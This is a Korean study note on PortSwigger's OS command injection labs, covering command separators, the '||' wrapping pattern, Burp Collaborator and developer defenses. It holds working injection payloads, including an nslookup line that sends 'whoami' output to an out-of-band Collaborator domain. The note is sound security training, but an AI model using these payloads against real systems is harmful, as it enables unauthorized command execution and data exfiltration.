# PortSwigger — OS Command Injection 학습 노트

> 외국계 은행 IT 개발 10년차 → 애플리케이션 보안(AppSec) 전환 준비
> 학습 도구: Burp Suite Community Edition
> 대상 주제: **OS Command Injection**

---

## 1. OS Command Injection 개요

웹앱이 **사용자 입력을 시스템(셸) 명령어에 넣어 실행**할 때, 입력에 추가 명령어를 끼워넣어 서버에서 실행시키는 공격. SQLi가 "쿼리에 끼어들기"라면, 이건 "OS 명령어에 끼어들기"다.

```
원래:  stockreport.pl 5 1           (productId=5, storeId=1)
공격:  storeId=1; whoami
   →  stockreport.pl 5 1; whoami    → whoami까지 실행됨
```

- `whoami` = 현재 명령을 실행 중인 사용자 계정. "명령 실행 성공" 증명용 단골 (예: `peter-B2HlTm`)
- 기타 확인용: `id`(uid/gid), `pwd`(현재 경로), `ls`(파일 목록)

---

## 2. 명령어 연결(구분) 문자

SQLi의 `--`, `'`에 해당하는 핵심 문자들.

| 문자 | 의미 |
|---|---|
| `;` | 앞 명령 끝내고 다음 명령 실행 (순차) |
| `&` | 앞 명령을 백그라운드로 두고 다음도 실행 |
| `&&` | 앞 명령이 **성공**하면 다음 실행 (AND) |
| `\|\|` | 앞 명령이 **실패**하면 다음 실행 (OR) |
| `\|` | 앞 명령의 **출력(stdout)**을 다음 명령의 **입력(stdin)**으로 연결 (파이프) |
| `` `명령` `` 또는 `$(명령)` | 명령어 치환 — 안쪽이 먼저 실행되어 결과로 치환됨 |

---

## 3. 랩별 풀이

| 랩 | 신호 | 핵심 페이로드 |
|---|---|---|
| simple case | 결과가 응답에 직접 표시 | `storeId=1\|whoami` |
| blind - time delays | 응답 **지연**으로 확인 | `email=x\|\|ping+-c+10+127.0.0.1\|\|` |
| blind - output redirection | 출력을 **파일로** 저장 후 읽기 | `email=\|\|whoami>/var/www/images/output.txt\|\|` |
| blind - OOB interaction | **DNS 조회** 발생으로 확인 | `email=x\|\|nslookup+x.<Collaborator>\|\|` |
| blind - OOB exfiltration | DNS 조회에 **데이터 실어** 유출 | `email=x\|\|nslookup+` + `` `whoami` `` + `.<Collaborator>\|\|` |

### 3.1 Simple case
결과가 응답에 바로 나옴.
```
productId=5&storeId=1|whoami
→ 응답: peter-B2HlTm  (현재 사용자)
```
> 여기서 `|`(파이프)는 왼쪽 출력을 오른쪽 입력으로 연결. `whoami`는 입력을 읽지 않으므로 왼쪽 출력은 버려지고, 응답에는 **맨 오른쪽 명령(whoami)의 출력만** 실림.

### 3.2 Blind - time delays
응답에 결과가 안 보일 때, **시간 지연**으로 실행 여부 확인.
```
email=x||ping+-c+10+127.0.0.1||
```
- `ping -c 10 127.0.0.1` → 자기 자신에게 핑 10번 → 약 10초 지연
- 응답이 ~10,000ms면 성공 (Burp Response 패널 우하단 시간 확인)

### 3.3 Blind - output redirection
지연도 애매하고 결과도 안 보일 때, **출력을 파일로 저장**한 뒤 그 파일을 읽어냄.
```
① 피드백 요청: email=||whoami>/var/www/images/output.txt||
② 이미지 요청: filename=output.txt   → 응답에 whoami 결과가 보임
```
- `>` = 출력 리다이렉트 (화면 대신 파일로 저장)
- 쓰기 가능한 웹 루트(`/var/www/images/`)에 저장 → 이미지 로더로 읽기

### 3.4 Blind - OOB interaction (Collaborator 필요)
응답·파일·지연이 다 막힐 때(특히 **비동기 실행**), 서버가 **외부로 DNS 조회**를 보내게 함.
```
email=x||nslookup+x.<Collaborator-subdomain>||
```
- Repeater에서 우클릭 → **Insert Collaborator payload**로 서브도메인 삽입
- Collaborator에 DNS 조회가 도착하면 성공
- ⚠️ **Burp Collaborator는 Pro 전용** → Community로는 실습 불가 (개념 이해로 대체)

### 3.5 Blind - OOB data exfiltration (Collaborator 필요)
OOB에서 한 걸음 더 — 명령의 **실제 출력을 DNS 서브도메인에 실어** 빼냄.
```
email=x||nslookup+`whoami`.<Collaborator-subdomain>||
```
- 백틱 안 `whoami`가 먼저 실행 → 결과가 도메인 앞에 붙음
- `peter.abc123.oastify.com` 형태로 조회 → Collaborator 로그의 서브도메인에서 `peter` 확인
- `` `...` `` 대신 `$(whoami)`도 동일
- 공백은 DNS에 안 실리므로 **공백 없는 짧은 값** 위주

---

## 4. `||` 샌드위치 패턴 (중요)

blind 랩들에서 페이로드를 `||...||`로 감싸는 이유.

```
email=x||내명령||
      │      │
      │      └─ 뒤 ||: 원래 명령의 "남은 꼬리"를 무력화 (문법 오류 방지)
      └─ 앞 ||: 원래 명령(x는 실패)을 끊고 내 명령 시작
```

- **앞 `||`**: `x`(더미, 실패 유도)가 실패 → OR이므로 뒤의 내 명령 실행.
  - 유효한 값(`test@gmail.net`)을 쓰면 **성공**해버려서 뒤가 실행 안 됨 → 그래서 더미 `x` 사용.
- **뒤 `||`**: 백엔드가 email 뒤에 붙이는 원래 인자/명령을 "내 명령이 실패하면 실행할 별개 명령"으로 분리 → 내 명령은 성공하니 실행 안 됨 → 깔끔하게 내 명령만 동작.

> `&&`(성공 시)가 아니라 `||`(실패 시)를 쓰는 게 포인트. 앞을 **일부러 실패**시켜 뒤를 반드시 돌린다.

---

## 5. 따로 공부한 개념 하이라이트

### 🔹 파이프(`|`)의 실제 동작
왼쪽 명령의 stdout을 오른쪽 명령의 stdin으로 연결. 응답에 실리는 건 **파이프라인 맨 오른쪽 명령의 출력**. `whoami`/`id`/`pwd`는 입력을 안 읽어서, 왼쪽에서 넘어온 내용은 무시됨.

### 🔹 127.0.0.1 (루프백 주소)
"자기 자신"을 가리키는 IP. 통신이 네트워크 밖으로 안 나가고 자신에게 되돌아옴(= localhost). time delay 랩에서 `ping 127.0.0.1`을 쓰는 이유: 외부 서버 불필요, 방화벽에 안 막힘, 항상 응답해서 안정적으로 지연 생성. `127.0.0.0/8` 전체가 루프백이지만 관례적으로 `127.0.0.1` 사용.

### 🔹 `>` 출력 리다이렉트
명령 출력을 화면 대신 파일로 저장. blind 상황에서 결과를 **읽을 수 있는 위치**(웹 루트)에 저장해 두고, 별도 요청으로 그 파일을 읽어내는 데 활용.

### 🔹 명령어 치환 (`` `cmd` `` / `$(cmd)`)
안쪽 명령이 먼저 실행되어 그 **출력으로 치환**됨. OOB exfiltration에서 `nslookup \`whoami\`.도메인` → `whoami` 결과가 도메인 앞에 붙어 데이터 유출 통로가 됨.

### 🔹 비동기 실행과 OOB의 필요성
명령이 응답과 **별개(비동기)**로 실행되면, 지연조차 응답에 영향을 안 줌. 응답·파일·시간이 모두 막힌 상황의 마지막 수단이 **OOB(DNS)**.

---

## 6. Burp Collaborator 정리

### Collaborator란
Burp가 제공하는 **외부 신호 수신 서버**. 고유 도메인(`xxxx.oastify.com`)을 발급하고, 그 도메인으로 오는 **DNS/HTTP 요청을 포착**해 보여줌. OOB 공격에서 "공격자의 외부 도메인" 역할.

### 작동 흐름 (OOB 공격 시)
```
1. payload에 Collaborator 서브도메인 삽입 (우클릭 → Insert Collaborator payload)
2. 요청 Send → 서버가 그 도메인으로 DNS 조회 시도
3. Burp → Collaborator 탭에서 Poll now
4. DNS 조회(interaction)가 잡히면 → 명령 실행 확인 (= 성공)
5. exfiltration이면, 조회의 서브도메인에 실린 데이터(whoami 결과 등) 확인
```

### 왜 DNS를 쓰나
- DNS 조회는 **방화벽을 잘 통과**함 (대부분 네트워크가 DNS를 허용)
- 응답·파일·시간 신호가 다 막혀도 "외부로 나가는" 채널로 활용 가능

### ⚠️ Community Edition 제약
- **Collaborator는 Burp Suite Professional 전용.** Community에는 없음.
- `Insert Collaborator payload` 메뉴가 없거나 비활성 → Community라서.
- **무료 대안**: Interactsh(projectdiscovery) 같은 OOB 툴로 직접 DNS 조회를 받아볼 수 있으나, 랩의 "Solved" 판정은 Collaborator 기준이라 배너가 안 켜질 수 있음.
- **BSCP 시험 시**: 시험 중에는 Burp Suite Professional이 무료 제공되어 Collaborator 사용 가능. (정책은 PortSwigger 공지 확인)

### 핵심
평가받는 건 "버튼 클릭"이 아니라 **판단 흐름**이다:
> 응답에 안 보임 → 파일로 못 뺌 → 지연도 안 통함(비동기) → **OOB로 전환** → `||nslookup x.도메인||` → 데이터까지 빼려면 `` `whoami` ``를 도메인에 붙임

이 흐름만 알면 payload 구성은 앞 랩들과 동일.

---

## 7. 개발자 관점 교훈

| 취약점 | 안전한 구현 |
|---|---|
| 사용자 입력을 셸 명령에 직접 연결 | **셸을 거치지 않는 API 사용** (예: 언어 내장 함수로 처리) |
| 어쩔 수 없이 명령 실행 시 | 인자를 **배열로 전달**하고 셸 해석 비활성화 (`shell=False`, `ProcessBuilder` 인자 분리) |
| 입력 검증 없음 | **allowlist 기반** 엄격 검증 (허용된 값만) |
| 상세 에러/출력 노출 | 블라인드라도 OOB로 뚫림 → 근본은 입력-명령 분리 |
| 웹 루트에 쓰기 권한 | output redirection 악용 → 최소 권한, 쓰기 경로 분리 |

> **핵심 원칙**: SQLi의 Prepared Statement처럼, 여기서도 **입력과 명령(코드)을 분리**하는 게 근본 방어. 가능하면 OS 명령 자체를 안 쓰고 언어 API로 대체. 블랙리스트 문자 필터는 우회됨.

---

## OS Command Injection 진행 현황

- [x] Simple case
- [x] Blind - time delays
- [x] Blind - output redirection
- [ ] Blind - OOB interaction (개념 이해, Collaborator 필요)
- [ ] Blind - OOB data exfiltration (개념 이해, Collaborator 필요)

**다음 주제**: SSRF → XSS → XXE → JWT

---

> ⚠️ 본 노트의 모든 기법은 PortSwigger Web Security Academy의 **허가된 실습 환경**에서만 사용함.
> 허가 없이 타 시스템에 테스트하는 것은 불법임.
